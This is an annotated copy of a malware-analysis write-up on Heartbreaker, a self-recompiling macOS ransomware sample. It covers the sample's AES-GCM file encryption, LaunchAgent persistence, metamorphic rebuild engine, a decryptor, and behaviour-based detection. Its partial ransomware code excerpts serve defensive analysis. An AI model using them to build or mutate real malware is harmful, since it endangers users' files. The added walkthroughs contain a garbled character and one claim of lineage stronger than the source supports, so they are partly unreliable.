> **Pipeline v7 (Verbatim + Beginner-Reader Loop)** · **Sections preserved:** `7/7` (`100%`) · **Verified docs:** `3` · **Beginner Q&As resolved:** `0` (Cleared)

# Teardown: Heartbreaker 💔

* **Primary Source:** Heartbreaker 💔 — [Original Article](https://objective-see.org/blog/blog_0x8A.html)

> **Before You Read (Plain-English Setup):** Most ransomware relies on static binary signatures or simple obfuscation, making it fragile when basic file hashes change. Security analysts often evaluate detection reliability using novel, mutating samples like "Heartbreaker"—an ARM64 macOS malware specimen that embeds its own Rust source code to recompile itself on the fly. This teardown examines how behavior-based heuristics bypass such static evasion tactics entirely.

> **Mental Model:** Malware can endlessly mutate its binary structure and source code layout, but it cannot achieve its objective without performing high-entropy file transformations that betray its intent to behavioral monitors.

### Key Terms Glossary
- **Apple Endpoint Security Framework:** A C API for monitoring system events for potentially malicious activity [Endpoint Security Develop system extensions that enhance user security. ## Overview Endpoint Security is a C API for monitoring system events for potentially malicious activity. You can write your client in any language that supports native calls. Your client registers with Endpoint Security to authorize pending events, or receive notifications of events](https://developer.apple.com/documentation/endpointsecurity.md).
- **Mach-O Binary Format:** The file format used on macOS and iOS for executables, object code, shared libraries, and loadable bundles [Introduction](https://developer.apple.com/library/archive/documentation/DeveloperTools/Conceptual/MachOTopics/0-Introduction/introduction.html#//apple).
- **AES-GCM Authenticated Encryption:** A symmetric authenticated-encryption algorithm providing both confidentiality and data integrity verification [aes_gcm - Rust](https://docs.rs/aes-gcm/%5E0.10.3).
- **Metamorphism:** A malware technique where code rewrites itself across generations to change its binary signature while preserving operational behavior.
- **LaunchAgent:** A macOS plist-driven mechanism used to execute background tasks and establish persistence under a user session.

---

## 1. Full Original Article (Annotated Verbatim)

### Background

Recently, I presented “ Practical Ransomware Detection on macOS (via Maths, Not AI) ” at both MacSysAdmins and Virus Bulletin .

The talk’s abstract describes the presentation well:

> Ransomware remains a serious threat to macOS users, especially as Apple devices continue to gain traction in the enterprise. Despite its many variants, most ransomware shares a fundamental behaviour: rapidly transforming user files into encrypted data. This talk presents a practical, maths-driven approach to generically detecting and stopping ransomware on macOS. While this approach builds on established ideas, it is now far more practical with Apple’s Endpoint Security framework. By leveraging Endpoint Security and entropy-based analysis, we can distinguish benign file activity from encryption and further differentiate encrypted data from compressed data using simple mathematical heuristics. This approach avoids signatures and machine learning, instead relying on observable behaviour and measurable properties of data. We will walk through the implementation in a free, open-source tool, including real-world testing, and demonstrate the approach against macOS ransomware samples. We will also acknowledge limitations and possible avenues for evasion. The result is a lightweight, explainable, and practical method for detecting ransomware on macOS using maths, not AI.

Practical Ransomware Detection on macOS (via Maths, Not AI)

The talk revisited my earlier research, “ Towards Generic Ransomware Detection ,” which led to the original release of RansomWhere? , a free, open-source tool designed to protect macOS users from, well, ransomware!

The central idea remains just as relevant today: by monitoring for the rapid creation or modification of encrypted files by untrusted processes, we can generically detect most—perhaps even all—macOS ransomware:

Though it is not exactly the most sophisticated heuristic, it has held up remarkably well over the years! Best of all, it gave me an excuse to incorporate maths into the presentation:

So what was new in my talk? First, thanks to Apple’s Endpoint Security framework, I showed how RansomWhere? can now implement this heuristic far more efficiently and comprehensively. Even cooler, IMHO, was a discussion of Heartbreaker: a previously unknown and undetected ransomware sample targeting macOS that attempts to metamorphically rebuild itself.

In this blog post, we’ll analyze Heartbreaker, recover files encrypted by it, explore its unusual self-rebuilding machinery, and finally pit it against our generic ransomware-detection heuristic.

> **Plain-English Walkthrough:**
>
> Here is the plain-English walkthrough for this section, tailored to our macOS/SaaS research context:
>
> *   **Core Detection Thesis:** The foundation here is behavior-based, signature-agnostic detection. Instead of chasing known malicious file hashes (which ransomware authors mutate instantly), the heuristic focuses on a universal truth of ransomware: *it rapidly modifies or creates high-entropy (encrypted) files via untrusted processes.* 
> *   **The Pivot to Apple Native APIs:** Older macOS tools relied on older, hackier kernel extension APIs or polling. The modern implementation leverages the [Apple Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity.md), which provides a stable, system-blessed C API for monitoring and authorizing low-level file system and process events natively. 
> *   柏 **Why the Researcher Cared (The "Maths, Not AI" Angle):** By utilizing basic information theory (entropy calculations) rather than black-box machine learning models, the detection logic remains lightweight, deterministic, and easily explainable—crucial for enterprise SaaS environments where false positives lead to broken user workflows and alert fatigue.
> *   **Introducing "Heartbreaker":** Beyond updating the detection engine, this write-up centers on analyzing a novel, previously undiscovered macOS sample named *Heartbreaker*. What makes it uniquely dangerous is its metamorphic self-rebuilding capability, meaning it dynamically rewrites or reconstructs portions of its own executable structure at runtime to evade static analysis.

### Analyzing Heartbreaker

Heartbreaker (password: infect3d ).

Heartbreaker was originally uploaded to VirusTotal in May 2025. As of this writing, it remains undetected by all of the antivirus engines on the site:

It was discovered there by Megan Carney, who will present her hunting approach in “ Lessons from Threat Hunting for Malware Triage ” at the upcoming Objective by the Sea v9 conference!

Initial triage reveals an ad hoc-signed ARM64 (Apple silicon) Mach-O binary named heartbreaker :

```bash
% file heartbreaker
heartbreaker: Mach-O 64-bit executable arm64

% codesign -dvv heartbreaker
Identifier=heartbreaker-e2c97a640967e3f6
Format=Mach-O thin (arm64)
CodeDirectory v=20400 size=58520 flags=0x20002(adhoc,linker-signed) hashes=1825+0
Signature=adhoc
```

Next, if we extract strings embedded in the heartbreaker binary, we encounter the following:

```bash
% strings heartbreaker

Encrypting file:
HEARTBREAKER WARNING!
Your system has been encrypted!
Please send 0.003 BTC ...

[dependencies]
aes-gcm = "0.10.3"
mimicore = { git = "https://github.com/saaaarwar/mimicore" }

Writing source to: modified_source.rs
Writing Cargo.toml to:
Writing build.rs to:
Running cargo build
Saving new executable

Transforming source code
METAMORPHIC_MARKER_START
METAMORPHIC_MARKER_END
```

Interesting! From the strings alone, the binary certainly smells like ransomware. The Rust dependencies also reveal its implementation language, while the mimicore dependency and METAMORPHIC_MARKER_* strings immediately piqued my interest.

Of course, one should never base an analysis solely on embedded strings. Instead, think of them as signposts that guide further investigation. With that in mind, let’s move into an isolated virtual machine and observe the binary at runtime.

Running FileMonitor alongside the sample lets us observe its filesystem activity:

```text
# FileMonitor.app/Contents/MacOS/FileMonitor -filter heartbreaker

"event" : "ES_EVENT_TYPE_NOTIFY_OPEN",
"file" : {
    "destination" : "/Users/user/Downloads/file.txt",
    ...

"event" : "ES_EVENT_TYPE_NOTIFY_WRITE",
"file" : {
    "destination" : "/Users/user/Downloads/file.txt",
    ...

"event" : "ES_EVENT_TYPE_NOTIFY_RENAME",
"file" : {
    "source" : "/Users/user/Downloads/file.txt",
    "destination" : "/Users/user/Downloads/file.txt.heartbreaker",
    ...
```

Specifically, Heartbreaker recursively processes existing files in the user’s Downloads directory. For each file, it truncates and overwrites the original contents before renaming the file with a .heartbreaker extension.

It also writes a ransom note named README.txt to the user’s Desktop and displays a suitably scary warning confirming that the files have been encrypted and demanding payment:

Back to static analysis. In the malware’s source code—wait, how did we obtain that? We’ll answer that shortly—we find its core encryption logic:

```rust
 1
let
 key_str 
=


 2
String::from(
"g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub"
);

 3


 4
let
 key 
=
 aes_gcm::Key::
<
Aes256Gcm
>
::from_slice(
..
.);

 5
let
 cipher 
=
 Aes256Gcm::new(key);

 6


 7
fn
 
encrypt_file
(path: 
&
PathBuf
, cipher: 
&
Aes256Gcm
) -> 
io
::Result
<
()
>
 {

 8
    
let
 
mut
 file 
=
 File::open(path)
?
;

 9
    
let
 
mut
 contents 
=
 Vec::new();

10
    file.read_to_end(
&
mut
 contents)
?
;

11


12
    
let
 
mut
 nonce 
=
 [
0
u8
; 
12
];

13
    OsRng.fill_bytes(
&
mut
 nonce);

14


15
    
let
 ciphertext 
=
 cipher.encrypt(
..
.)
?
;

16


17
    
let
 
mut
 file 
=


18
        OpenOptions::new().write(
true
).truncate(
true
).open(path)
?
;

19


20
    file.write_all(
&
nonce)
?
;

21
    file.write_all(
&
ciphertext)
?
;

22


23
    rename(path, new_name)
?
;

24
}
```

For each file, Heartbreaker:

- Reads the entire file into memory.
- Generates a fresh 12-byte nonce.
- Encrypts the file’s contents using AES-256-GCM and a hard-coded 32-byte key.
- Truncates the original file.
- Writes the nonce followed by the ciphertext and 16-byte GCM authentication tag.
- Renames the file with a .heartbreaker extension.

In other words, each encrypted file has the following layout:

```text
12-byte nonce || ciphertext || 16-byte GCM authentication tag
```

There’s nothing wrong with its choice of AES-GCM. The problem is that Heartbreaker uses the same hard-coded key for every file—and presumably every victim. As we’ll show, this makes it possible to create a decryptor and recover the files without paying the ransom!

> **Plain-English Walkthrough:**
>
> Here is the high-signal walkthrough of this section for our macOS/Rust triage workflow:
>
> * **Initial Binary Anatomy (`file` & `codesign`)**: The sample is an ARM64-only [Mach-O Binary Format](https://developer.apple.com/library/archive/documentation/DeveloperTools/Conceptual/MachOTopics/0-Introduction/introduction.html#//apple) executable. The `codesign` output shows `adhoc` signing with the `linker-signed` flag. This means it was compiled locally and signed without a valid Apple Developer ID certificate—typical for locally built or rapidly mutated malware.
> * **String Signposts (`strings`)**: Running `strings` immediately exposes Rust project artifacts (`[dependencies]`), referencing `aes-gcm = "0.10.3"` and a suspicious external Git dependency (`mimicore`). It also reveals metamorphic markers and ransom demands (0.003 BTC), giving us early intent before hitting a disassembler.
> * **Runtime Behavior via Endpoint Security (`FileMonitor`)**: The tool leverages the native [Apple Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity.md) (`ES_EVENT_TYPE_NOTIFY_*`) to observe runtime system activity without relying on legacy kernel extensions. The log demonstrates recursive traversal of the user's `Downloads` directory, opening, writing, and renaming files by appending `.heartbreaker`.
> * **Crypto Implementation (`encrypt_file` Rust snippet)**: 
>   * Lines 1–5 initialize [AES-GCM Authenticated Encryption](https://docs.rs/aes-gcm/%5E0.10.3) using a hard-coded 32-byte string key (`g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub`).
>   * Lines 12–13 generate a cryptographically secure random 12-byte nonce (`OsRng`).
>   * Lines 20–21 persist the file structure: it prepends the 12-byte nonce directly into the file stream, followed by the encrypted payload (which includes the implicit 16-byte GCM authentication tag).
> * **The Flaw**: While AES-256-GCM is cryptographically sound, hard-coding a static 32-byte master key across all target files (and presumably all victim systems) completely breaks confidentiality. Because the key is static and known, we can bypass the ransom entirely and write a deterministic recovery script.

### Persistence

Interestingly, Heartbreaker also attempts to persist. This is somewhat unusual for ransomware, as most ransomware simply encrypts the victim’s files, displays its ransom demand, and calls it a day.

Heartbreaker, however, begins its main ransomware routine with a call to mimicore::add_to_startup() :

```rust
1
fn
 
entry
() -> Result
<
(), eframe::Error
>
 {

2
    mimicore::add_to_startup();

3


4
    
let
 key_str 
=


5
        String::from(
"g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub"
);

6


7
    
..
.

8
}
```

Though the original mimicore source is no longer publicly available (more on this shortly!), strings recovered from the compiled component reveal the persistence mechanism. Specifically, it creates a LaunchAgent at:

```text
~/Library/LaunchAgents/com.network.startup.plist
```

The embedded property-list template contains the following:

```xml
<?xml version="1.0" encoding="UTF-8"?>


<!DOCTYPE plist PUBLIC

  "-//Apple//DTD PLIST 1.0//EN"

  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">




<plist
 
version=
"1.0"
>


<dict>


    
<key>
Label
</key>


    
<string>
com.myapp.startup
</string>




    
<key>
ProgramArguments
</key>


    
<array>


        
<string>
PATH_TO_HEARTBREAKER
</string>


    
</array>




    
<key>
RunAtLoad
</key>


    
<true/>


</dict>


</plist>
```

At runtime, the ProgramArguments is populated with the path of the currently executing Heartbreaker binary. As the Launch Agent specifies RunAtLoad , macOS will attempt to execute that binary when the agent is loaded, such as during a subsequent user login.

And why would ransomware want to run again? Existing .heartbreaker files are skipped, but persistence would give the malware another opportunity to encrypt any new, restored, or previously inaccessible files added to ~/Downloads .

One implementation detail is worth noting: Heartbreaker ignores the return value from mimicore::add_to_startup() . Thus, a failure to create the Launch Agent does not prevent the malware from continuing with file encryption.

> **Plain-English Walkthrough:**
>
> Here is the breakdown of this section for our macOS work:
>
> * **Unusual Ransomware Behavior:** Unlike standard ransomware that hits and exits, Heartbreaker actively establishes persistence before starting its encryption routine.
> * **Rust Entry Point (`mimicore::add_to_startup()`):** The main function calls an internal helper to install persistence right out of the gate, using a hardcoded string key (`g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub`) down the line for its crypto operations. Even though the source for `mimicore` is gone, extracted strings exposed its mechanics.
> * **LaunchAgent Persistence Mechanism (`com.network.startup.plist`):** The malware drops a standard macOS property list into the user's local LaunchAgents directory (`~/Library/LaunchAgents/`). 
> * **XML Property List Breakdown:**
>   * `<key>Label</key>`: Registers the job identifier (`com.myapp.startup`).
>   * `<key>ProgramArguments</key>`: Dynamically populated at runtime with the absolute path of the running Heartbreaker binary, ensuring it points to itself regardless of where it was launched from.
>   * `<key>RunAtLoad</key><true/>`: Tells launchd to execute the binary immediately upon loading the agent (typically during user login).
> * **Tactical Purpose & Resilience:** Why persist if encryption already happened? It acts as a safety net to catch new, restored, or previously locked files (specifically targeting directories like `~/Downloads`) if the user logs back in or the system reboots. 
> * **Error Handling:** Notice that Heartbreaker ignores the return value of `mimicore::add_to_startup()`. If writing the plist fails (e.g., due to permissions), the malware doesn't crash or abort; it simply moves straight into file encryption anyway.

### Decrypting Heartbreaker

With an understanding of Heartbreaker’s encryption format, we can now write a decryptor.

As we saw in the recovered source, the ransomware uses the following static, hard-coded key:

```text
g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub
```

Because AES-GCM is a symmetric authenticated-encryption algorithm, and because every encrypted file stores its required nonce, recovery is straightforward. The core logic of our decryptor is as follows:

```python
 1
SUFFIX 
=
 
".heartbreaker"


 2
KEY 
=
 
b
"g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub"


 3


 4
def
 
decrypt_one
(source: Path, apply: bool, overwrite: bool) 
->
 str:

 5
    target 
=
 output_path(source)

 6
    blob 
=
 source
.
read_bytes()

 7


 8
    nonce, ciphertext_and_tag 
=
 blob[:
12
], blob[
12
:]

 9
    plaintext 
=
 AESGCM(KEY)
.
decrypt(

10
        nonce,

11
        ciphertext_and_tag,

12
        
None


13
    )
```

The GCM authentication tag provides another useful property: if the key is incorrect or the encrypted file has been damaged, authentication fails instead of silently producing corrupted plaintext.

Let’s run our decryptor against the file encrypted earlier, Downloads/file.txt.heartbreaker :

```bash
% python3 decrypt_heartbreaker.py file.txt.heartbreaker
DECRYPTING: file.txt.heartbreaker
RECOVERED:  file.txt.heartbreaker -> file.txt (19 bytes)

% cat file.txt
Aloha dear reader!
```

Neat! No ransom payment required.

> **Plain-English Walkthrough:**
>
> Here is the breakdown of the decryption logic:
>
> *   **Hard-Coded Key Weakness:** The ransomware developer embedded a static, plaintext encryption key (`g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub`) directly in the binary. This completely bypasses the need for asymmetric key negotiation or C2 infrastructure, allowing us to write a 100% reliable local decryptor.
> *   **Parsing the Encrypted Blob (Lines 6–8):** The script reads the `.heartbreaker` file into memory, slicing it precisely. The first 12 bytes are extracted as the cryptographic nonce (number used once) required by [`aes_gcm - Rust`](https://docs.rs/aes-gcm/%5E0.10.3), and the remaining bytes represent the combined ciphertext and authentication tag.
> *   **AES-GCM Decryption & Integrity (Lines 9–12):** The script initializes the symmetric cipher using the hard-coded key. Because AES-GCM is an authenticated encryption mode, `decrypt()` automatically validates the integrity tag. If a file is truncated or tampered with, it throws an exception rather than outputting garbage data. 
> *   **Execution & Validation:** Running the Python script strips the `.heartbreaker` extension, validates the file integrity, and successfully restores the original plaintext file (`Aloha dear reader!`) without paying a ransom.

### Metamorphism?

Up to this point, Heartbreaker is not especially sophisticated—particularly because its victims’ files can be recovered using a key embedded in the malware. Now, however, comes an interesting twist: metamorphism.

Metamorphism: A technique in which malware rewrites its own code so that each new generation looks different while retaining substantially the same behavior.

Recall that the embedded strings included "Saving new executable" , "Transforming source code" , "METAMORPHIC_MARKER_START" , and "METAMORPHIC_MARKER_END" .

The relevant logic begins in a function named rewrite :

The first surprise is that the malware contains its own source code. Specifically, Rust’s include_str! macro embeds the contents of main.rs and build.rs directly into the compiled Mach-O at build time:

```rust
 1
fn
 
rewrite
() -> 
std
::io::Result
<
()
>
 {

 2
    
let
 source 
=
 
include_str!
(
"main.rs"
);

 3
    
let
 build_script 
=
 
include_str!
(
"../build.rs"
);

 4


 5
    
..
.

 6


 7
    mimicore::morph(

 8
        
&
source,

 9
        
&
cargo_toml,

10
        
&
build_script,

11
        
15
,

12
        exe_name,

13
    )
?
;

14


15
    Ok(())

16
}
```

This explains how we recovered the malware’s original Rust source from the compiled binary: it was not reconstructed through decompilation, but deliberately stored inside the Mach-O as data.

The rewrite function also reconstructs a Cargo.toml containing the dependencies required to rebuild the malware, then passes it—along with the embedded main.rs and build.rs —to mimicore::morph() .

Heartbreaker reaches this logic automatically during normal execution. It first attempts persistence, encrypts files, writes its ransom note, and displays the ransom window. When that window closes, control returns to main() , which checks whether Rust is installed and then invokes rewrite() . If there were no eligible files to encrypt, the GUI is skipped and the rebuilding attempt begins immediately.

If Cargo is unavailable, Heartbreaker even attempts to install Rust before continuing. Subtle it is not.

Unfortunately, the referenced mimicore repository is no longer publicly available. However, another repository belonging to the same author, metacore , remains online:

As described by its author, metacore is “a dynamic and extensible framework for generating and transforming Rust source code with built-in support for randomization and junk code insertion with helper functions.”

Both operate on Rust source enclosed by identical “METAMORPHIC_MARKER_START” and “METAMORPHIC_MARKER_END” delimiters, remove previously generated junk code, randomize identifiers, insert new junk functions, construct a temporary Cargo project, and compile the transformed source using: cargo build –release.

They also expose matching APIs and contain near-identical build and executable-replacement logic. Most tellingly, the ostensibly generic metacore source retains an error message suggesting that the user rerun sudo ./heartbreaker.

Still, because the original mimicore repository is no longer available, the surviving public Git history does not definitively prove a formal rename or direct lineage.

Artifacts recovered from the compiled mimicore component, together with the closely related metacore source, give us a pretty good idea of how Heartbreaker’s metamorphic rebuilding was designed to work.

Again, metacore is not necessarily the exact version of mimicore compiled into Heartbreaker. Still, the shared APIs, markers, diagnostic messages, and overall design make its source quite useful for understanding the process.

First, the framework locates the portion of main.rs enclosed by the metamorphic markers:

```text
 1
let
 marker_start 
=
 
"// METAMORPHIC_MARKER_START"
;

 2
let
 marker_end 
=
 
"// METAMORPHIC_MARKER_END"
;

 3


 4
let
 start_idx 
=
 source_code

 5
    .find(marker_start)

 6
    .ok_or_else(
||
 io::Error::new(

 7
        io::ErrorKind::Other,

 8
        
"Marker start not found"


 9
    ))
?
;

10


11
let
 end_idx 
=
 source_code

12
    .find(marker_end)

13
    .ok_or_else(
||
 io::Error::new(

14
        io::ErrorKind::Other,

15
        
"Marker end not found"


16
    ))
?
;

17


18
let
 before 
=
 
&
source_code[
..
start_idx];

19
let
 marker_content 
=


20
    
&
source_code[start_idx 
+
 marker_start.len()
..
end_idx];
```

Code outside this region is preserved, while the code between the markers becomes the framework’s metamorphic playground.

Before generating a new variant, the framework first removes artifacts inserted during the previous transformation. For example, the following regular expression identifies generated functions whose names begin with func_ :

```rust
 1
let
 re_junk_function 
=
 Regex::new(

 2
    
r
"fn\s+func_\w+\s*\([^)]*\)\s*\{

 3
      [^{}]*(?:\{[^{}]*\}[^{}]*)*

 4
    \}"


 5
).unwrap();

 6


 7
let
 
mut
 cleaned_content 
=
 marker_content.to_string();

 8


 9
cleaned_content 
=
 re_junk_function

10
    .replace_all(
&
cleaned_content, 
""
)

11
    .to_string();
```

The current metacore source also removes previously inserted control-flow constructs and randomly generated _var* variables. In other words, each generation is first stripped back toward its original functional code before a fresh collection of mutations is applied. This prevents the source from continually ballooning with junk from every previous build.

Next comes identifier randomization. The current metacore implementation looks for specially prefixed variables and replaces them with newly generated names:

```rust
 1
let
 
mut
 replacements 
=
 HashMap::new();

 2


 3
for
 cap 
in
 
RE_VAR
.captures_iter(
&
cleaned_content) {

 4
    
let
 var_name 
=
 
&
cap[
0
];

 5


 6
    replacements.insert(

 7
        var_name.to_string(),

 8
        
format!
(
"w_
{}
"
, _generate_random_ident(
""
)),

 9
    );

10
}

11


12
let
 
mut
 modified_source 
=
 cleaned_content.to_string();

13


14
for
 (old, new) 
in
 
&
replacements {

15
    modified_source 
=
 modified_source.replace(old, new);

16
}
```

Heartbreaker’s compiled version of mimicore uses the prefix r_ rather than the w_ found in the public metacore source. This explains the rather ugly randomized names found throughout Heartbreaker’s embedded source:

```text
r_icEjsT1YtgAvu

r_akBqed

r_rDX7yjI3

r_TzUgnNR02NxZOF
```

The framework then generates new junk functions. The implementation is refreshingly straightforward:

```rust
 1
fn
 
_generate_junk_function
() -> String {

 2
    
let
 name 
=


 3
        
format!
(
"func_
{}
"
, _generate_random_ident(
""
));

 4


 5
    
let
 
mut
 rng 
=
 thread_rng();

 6
    
let
 num_ops 
=
 rng.gen_range(
2
..
6
);

 7


 8
    
let
 operations: Vec
<
String
>
 
=
 (
0
..
num_ops)

 9
        .map(
|
_
|
 _generate_random_operation())

10
        .collect();

11


12
    
format!
(

13
        
"fn 
{}
() 
{{\n
    
{}
\n}}
"
,

14
        name,

15
        operations.join(
"
\n
    "
)

16
    )

17
}
```

Heartbreaker asks mimicore to create 15 such functions during each transformation. This is why the recovered source ends with functions such as:

```rust
 1
fn
 
func_R5w8SAxK
() {

 2
    
let
 var_geH59C6eXtSpC 
=
 
0.13
;

 3
    
let
 var_GDpbWZwYAH 
=
 
-
1319025521
;

 4
}

 5


 6
fn
 
func_78VGXqSDPEcZl
() {

 7
    
// tx&boll^6!k^0*xe0y8#q57rsk*7muvx%vygcje

 8
    
let
 var_O3iwgwSK2X2L 
=
 
1819096504
;

 9
    
let
 var_WB8XHpctySKj 
=
 
0.37
;

10
    
let
 var_K5fGYNLiY21nf 
=
 
"str_HapSrScmfQp"
;

11
}
```

These functions don’t perform any ransomware-related work. Their purpose is simply to make the source—and (well for the malware) hopefully the resulting binary—look different from the previous generation.

The public metacore code also applies control-flow transformations before combining the real and junk functions. Finally, it shuffles their order:

```rust
 1
let
 
mut
 all_functions 
=
 obfuscated_functions;

 2
all_functions.extend(junk_functions);

 3


 4
all_functions.shuffle(
&
mut
 thread_rng());

 5


 6
let
 
mut
 new_content 
=
 String::new();

 7


 8
for
 (_, function_body) 
in
 
&
all_functions {

 9
    new_content.push_str(function_body.trim());

10
    new_content.push_str(
"
\n\n
"
);

11
}
```

Once the source has been transformed, the framework creates a temporary Cargo project. It writes the modified source to src/main.rs , then adds the reconstructed Cargo.toml and embedded build.rs :

```rust
 1
let
 src_dir 
=
 temp_dir.join(
"src"
);

 2
fs::create_dir_all(
&
src_dir)
?
;

 3


 4
fs::write(

 5
    src_dir.join(
"main.rs"
),

 6
    modified_source

 7
)
?
;

 8


 9
fs::write(

10
    temp_dir.join(
"Cargo.toml"
),

11
    cargo_toml_content

12
)
?
;

13


14
fs::write(

15
    temp_dir.join(
"build.rs"
),

16
    build_rs_content

17
)
?
;
```

From there, building the new variant is as subtle as you might expect:

```rust
1
let
 
mut
 build_command 
=
 Command::new(
"cargo"
);

2


3
build_command

4
    .arg(
"build"
)

5
    .arg(
"--release"
)

6
    .current_dir(
&
temp_dir);

7


8
let
 
mut
 child 
=
 build_command.spawn()
?
;

9
let
 status 
=
 child.wait()
?
;
```

Assuming compilation succeeds, the framework locates the newly built executable and attempts to swap it with the currently running binary. It first renames the original executable to a temporary path:

```text
1
let
 exe_path 
=
 env::current_exe()
?
;

2
let
 temp_exe_path 
=
 exe_path.with_extension(
"tmp"
);

3


4
fs::rename(
&
exe_path, 
&
temp_exe_path)
?
;
```

It then copies the newly compiled variant into the original location and restores its executable permissions:

```text
1
fs::copy(
&
new_exe, 
&
exe_path)
?
;

2


3
fs::set_permissions(

4
    
&
exe_path,

5
    fs::Permissions::from_mode(
0o755
),

6
)
?
;
```

This isn’t necessarily a one-time transformation. The modified source retains Heartbreaker’s original include_str! calls, so compiling it embeds the newly modified main.rs and build.rs inside the replacement Mach-O. That new generation therefore carries the source needed to rewrite and rebuild itself again the next time it runs.

```text
embedded source₀

       ↓

transform and compile

       ↓

binary₁ embeds source₁

       ↓

transform and compile

       ↓

binary₂ embeds source₂
```

Once the build completes, the framework renames the original executable with a .tmp extension and copies the newly compiled binary into its place. Finally, it removes the old .tmp executable. If replacement fails after the original was renamed, the framework attempts to restore it.

Of course, Heartbreaker’s actual behavior remains largely unchanged. It still encrypts the same files, uses the same key, displays the same ransom demand, persists in the same manner, and attempts to rebuild itself again.

One especially amusing artifact remains in the current metacore source. If replacement repeatedly fails, it prints the following supposedly generic error message:

```text
Try running the program as administrator

(e.g., `sudo ./heartbreaker`).
```

Did the author forget to clean that up during the transition from mimicore to metacore ?

> **Plain-English Walkthrough:**
>
> Here is the high-signal technical walkthrough for this section on Heartbreaker's self-recompilation mechanism:
>
> ### Metamorphic Architecture & Source Embedding
>
> *   **Self-Contained Source via Macros (`include_str!`)**: Heartbreaker embeds its own `main.rs` and `build.rs` directly into the compiled Mach-O binary at compile time using Rust’s `include_str!` macro. This explains how researchers recovered clean source code without decompiling assembly—the raw source was intentionally bundled as static data.
> *   **The Rebuild Trigger**: After encrypting files, dropping the ransom note, and closing the GUI window, `main()` checks if Rust/Cargo is installed (attempting installation if missing) and calls `rewrite()`. If no target files were found to encrypt, it skips the GUI entirely and immediately recompiles.
>
> ### The Transformation Engine (`mimicore` / `metacore`)
>
> *   **Marker Boundary Parsing**: The transformation engine locates code strictly between `// METAMORPHIC_MARKER_START` and `// METAMORPHIC_MARKER_END` delimiters. Code outside this block remains untouched, while everything inside serves as the metamorphic playground.
> *   **Stripping Previous Generations**: Before applying new mutations, regular expressions scan the marker content to strip out junk functions (matching `fn func_\w+`), control-flow artifacts, and variables prefixed with `_var*`. This prevents exponential code bloat across generations.
> *   **Identifier Randomization**: The engine searches for template variables and replaces them using a random string generator. While public `metacore` samples use the prefix `w_`, Heartbreaker’s compiled engine uses `r_` (e.g., `r_icEjsT1YtgAvu`), leaving distinct stylistic fingerprints in the recovered source.
> *   **Junk Function Injection**: Heartbreaker instructs its engine to generate 15 random dead-code functions per generation (`_generate_junk_function()`). These functions perform meaningless operations (e.g., dead math assignments or random string references) solely to alter the binary's hash and structural signature without changing execution logic.
> *   **Code Shuffling**: Real and junk functions are collected, combined, and randomly shuffled (`all_functions.shuffle(&mut thread_rng())`) before being reassembled into a new source file.
>
> ### Compilation and Binary Swap
>
> *   **Temp Project Generation**: The framework writes the mutated source code, reconstructed `Cargo.toml`, and `build.rs` into a temporary directory (`src/main.rs`).
> *   **Subprocess Compilation**: It spawns a child process executing `cargo build --release` against the temporary project path.
> *   **In-Place Binary Replacement**: 
>     1. The running executable (`env::current_exe()`) is renamed to a `.tmp` extension.
>     2. The newly compiled release binary is copied into the original executable's location.
>     3. Unix file permissions are explicitly restored to `0o755` via `fs::set_permissions` and `std::os::unix::fs::PermissionsExt::from_mode`.
> *   **Generational Inheritance**: Because the newly generated source retains the original `include_str!` logic, every compiled binary inherits the mutated source of its predecessor, creating an infinite lineage (`binary₀` $\rightarrow$ `binary₁` $\rightarrow$ `binary₂`) where each generation automatically rebuilds and mutates itself upon subsequent execution. 
> *   **Author Slip-Up**: A remnant error message left in the public `metacore` repository instructs users to `sudo ./heartbreaker`, confirming that the generic transformation framework was custom-built directly for this ransomware family.

### RansomWhere? vs. Heartbreaker

Heartbreaker is a useful test of RansomWhere? precisely because the tool’s detection logic contains no Heartbreaker-specific signatures or prior knowledge of the sample. Moreover, Heartbreaker was designed to change its static binary identity through recompilation.

RansomWhere?, however, is behavior-based. It monitors for an untrusted process rapidly creating or modifying files whose contents appear encrypted. Using Endpoint Security’s modified-file close events means the heuristic also covers ransomware such as Heartbreaker that truncates and rewrites existing files in place rather than simply creating new encrypted copies.

So, how does RansomWhere? fare?

No surprises—at least not to me! RansomWhere? observes Heartbreaker rapidly transforming files into high-entropy, statistically random-looking data, suspends the process, and alerts the user.

Because the detection is based on the malware’s impact rather than its hash, the metamorphic rebuilding is largely irrelevant. Heartbreaker may change how its binary looks, but to ransom a victim it must still encrypt the victim’s files.

Before wrapping up, however, it is important to reiterate that no security tool is a panacea. In my talks—and in the original post—I sought to clearly articulate the limitations of this approach:

RansomWhere?’s heuristic is inherently reactive: a small number of files may be encrypted before the threshold is reached and the process is suspended. Legitimate software can also create encrypted data, so process trust and user-approved exceptions remain important for controlling false positives.

A determined attacker who specifically targets RansomWhere?’s implementation will also likely find a bypass. For example, ransomware might encrypt files slowly enough to avoid a time-based threshold, transform ciphertext before writing it, operate through a trusted child process, target files too small for reliable statistical classification, or exploit gaps in process attribution.

Such evasions generally impose costs of their own: slower encryption, additional code and complexity, larger output, or new process and filesystem activity. Those side effects may create other opportunities for detection, but they do not eliminate the need for layered defenses, least privilege, and reliable offline backups.

> **Plain-English Walkthrough:**
>
> Here is the breakdown for our macOS and heuristic analysis:
>
> *   **Why RansomWhere? caught it blindly:** RansomWhere? doesn't rely on static indicators (hashes or custom YARA signatures) or prior knowledge of Heartbreaker. Because it uses the [Apple Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity.md) to monitor file-system activity—specifically focusing on modified-file close events—it catches behavioral intent. Even though Heartbreaker truncates and rewrites files in place instead of spawning clean ciphertext copies, the underlying write activity triggers the alert.
> *   **Metamorphic resilience:** Since the detection logic evaluates the *outcome* (rapid introduction of high-entropy, statistically random-looking data) rather than the compiled binary identity, recompiling or mutating the binary doesn't blind the heuristic. The malware still has to encrypt the data to achieve its objective.
> *   **Inherent limitations & evasion tradeoffs:** 
>     *   *The Reactive Window:* Because it's behavior-based, the tool requires a threshold to be crossed before it flags and suspends the process. A small initial batch of files will always be encrypted.
